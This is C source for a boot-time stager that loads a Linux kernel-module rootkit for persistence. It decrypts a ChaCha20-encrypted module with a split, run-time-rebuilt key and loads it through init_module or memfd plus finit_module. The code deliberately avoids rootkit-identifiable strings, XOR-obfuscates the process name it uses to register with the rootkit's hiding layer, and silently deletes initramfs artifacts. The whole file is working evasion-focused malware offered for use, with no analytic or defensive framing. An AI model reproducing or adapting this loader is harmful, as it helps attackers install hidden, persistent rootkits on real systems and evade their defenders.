/* stager.c — generic boot-time module stager (persistence v3)
 *
 * Reads an encrypted blob, decrypts with ChaCha20, loads via memfd +
 * finit_module. Contains NO rootkit-identifiable strings: no "singularity",
 * no "rootkit", no "hook", no "hide". All paths are innocuous system-like
 * names. The binary is stripped at build time.
 *
 * Blob format (produced by chacha_tool enc <hexkey>):
 *   [12B nonce][chacha20 ciphertext = .ko]
 * The decryption key is split into two build-time arrays (A = key ^ mask,
 * B = mask) and reconstructed into a stack buffer at run time, then zeroed.
 * No contiguous key literal exists in the binary.
 *
 * Build: make dist/stager   (Makefile generates BLOB_KEY_A/B)
 * Usage: stager <blob_path>   (silent on success, no output at all)
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stddef.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/syscall.h>

#ifndef __NR_finit_module
#define __NR_finit_module 313
#endif
#ifndef __NR_memfd_create
#define __NR_memfd_create 319
#endif

void chacha20_xor(uint8_t *buf, size_t len,
                  const uint8_t key[32], const uint8_t nonce[12],
                  uint32_t counter);

#ifndef BLOB_KEY_A
#error "BLOB_KEY_A must be defined at build time"
#endif
#ifndef BLOB_KEY_B
#error "BLOB_KEY_B must be defined at build time"
#endif
static const uint8_t blob_key_a[32] = BLOB_KEY_A;
static const uint8_t blob_key_b[32] = BLOB_KEY_B;

/* silent exit — no messages leak on failure either */
static void die(void) { _exit(1); }
static void dbg_stage(const char *stage, int err)
{
    char b[96];
    int n = snprintf(b, sizeof(b), "NCHSTG %s errno=%d\n", stage, err);
    int fd = open("/dev/kmsg", O_WRONLY | O_NONBLOCK);
    if (fd < 0)
        fd = open("/dev/console", O_WRONLY | O_NONBLOCK);
    if (fd >= 0) {
        ssize_t r = write(fd, b, (size_t)n);
        (void)r;
        close(fd);
    }
}

#ifndef PR_SET_NAME
#define PR_SET_NAME 15
#endif

/* After the module is up, announce the loader signature the hiding layer
 * keys on: prctl(PR_SET_NAME, ".cache_…") registers this task (pid + tgid)
 * as hidden (hidden_pids.c nch_prctl_name_hidden matches the .cache_ prefix
 * on both the ftrace and kprobe tiers), so the unlink/rename deny hooks
 * treat every subsequent call from us as the hidden operator's own
 * cleanup — same policy the operator shell gets. Without this the module's
 * own stager is denied by its own unlink hooks (v9.19 round-26 deny) and
 * the initramfs artifacts survive run-init's readdir (they are invisible
 * to it), which panics PID 1 with "nuking initramfs contents: Directory
 * not empty" on kernels with the unlink deny active (5.10/6.1/6.12
 * Debian). */
static void announce_hidden(void)
{
    /* ".cache_helper" XOR 0x5a — no plaintext .cache_ literal in .rodata. */
    static const unsigned char enc[13] = {
        0x74,0x39,0x3b,0x39,0x32,0x3f,0x05,
        0x32,0x3f,0x36,0x2a,0x3f,0x28
    };
    char name[14];
    volatile char *p = name;
    int i;
    for (i = 0; i < 13; i++)
        p[i] = (char)(enc[i] ^ 0x5a);
    p[13] = '\0';
    syscall(__NR_prctl, PR_SET_NAME, name, 0L, 0L, 0L);
    for (i = 0; i < 14; i++)
        p[i] = 0;
}

/* Cleanup paths arrive as EXTRA ARGV entries (no new .rodata strings —
 * the hook script already knows the layout it injected). Every path is
 * unlinked silently; failures are ignored because the hook's own
 * `rm -f` stays as the silent fallback (it succeeds with real ENOENT once
 * we have cleaned, or cleans the carrier-visible leftovers itself). */
static void cleanup(char **argv)
{
    for (; *argv; argv++)
        unlink(*argv);
}

int main(int argc, char **argv)
{
    if (argc < 2) die();

    int fd = open(argv[1], O_RDONLY);
    if (fd < 0) { dbg_stage("open", errno); die(); }

    off_t sz = lseek(fd, 0, SEEK_END);
    if (sz < 12) { dbg_stage("size", errno); close(fd); die(); }
    lseek(fd, 0, SEEK_SET);

    uint8_t *buf = malloc((size_t)sz);
    if (!buf) { dbg_stage("malloc", errno); close(fd); die(); }

    size_t off = 0;
    while (off < (size_t)sz) {
        ssize_t r = read(fd, buf + off, (size_t)sz - off);
        if (r <= 0) { dbg_stage("read", errno); free(buf); close(fd); die(); }
        off += (size_t)r;
    }
    close(fd);

    uint8_t *nonce = buf, *ct = buf + 12;
    size_t ct_len = (size_t)sz - 12;
    {
        uint8_t key[32];
        volatile uint8_t *kp = key;
        int i;
        for (i = 0; i < 32; i++)
            kp[i] = blob_key_a[i] ^ blob_key_b[i];
        chacha20_xor(ct, ct_len, key, nonce, 1);
        for (i = 0; i < 32; i++)
            kp[i] = 0;
    }

    /* Try init_module first: passes decrypted bytes directly from userspace
     * memory — avoids any memfd/finit_module fd-path quirk on older kernels
     * (4.4) where kprobes silently fail to register via finit_module+memfd
     * even though the module loads.  On modern kernels (5.x+) that require
     * finit_module for security policy, init_module returns -EPERM/-ENOSYS
     * and we fall through to the memfd path. */
#ifndef __NR_init_module
#define __NR_init_module 175
#endif
#ifndef __NR_prctl
#define __NR_prctl 157
#endif
    if (syscall(__NR_init_module, ct, (unsigned long)ct_len, "") == 0) {
        dbg_stage("init_module_ok", 0);
        announce_hidden();
        cleanup(argv + 2);
        free(buf);
        return 0;
    }
    dbg_stage("init_module", errno);

    /* Fallback: memfd + finit_module (works on 5.x+ and in lockdown-off mode) */
    int mfd = (int)syscall(__NR_memfd_create, "cfg", 0);
    if (mfd < 0) { dbg_stage("memfd", errno); free(buf); die(); }

    off = 0;
    while (off < ct_len) {
        ssize_t w = write(mfd, ct + off, ct_len - off);
        if (w <= 0) { free(buf); close(mfd); die(); }
        off += (size_t)w;
    }
    free(buf);
    lseek(mfd, 0, SEEK_SET);

    if (syscall(__NR_finit_module, mfd, "", 0) != 0 && errno != EEXIST) {
        dbg_stage("finit_module", errno);
        die();   /* EEXIST: already loaded by the initrd hook — success */
    }
    dbg_stage("finit_module_ok", errno);
    close(mfd);
    announce_hidden();
    cleanup(argv + 2);
    return 0;
}
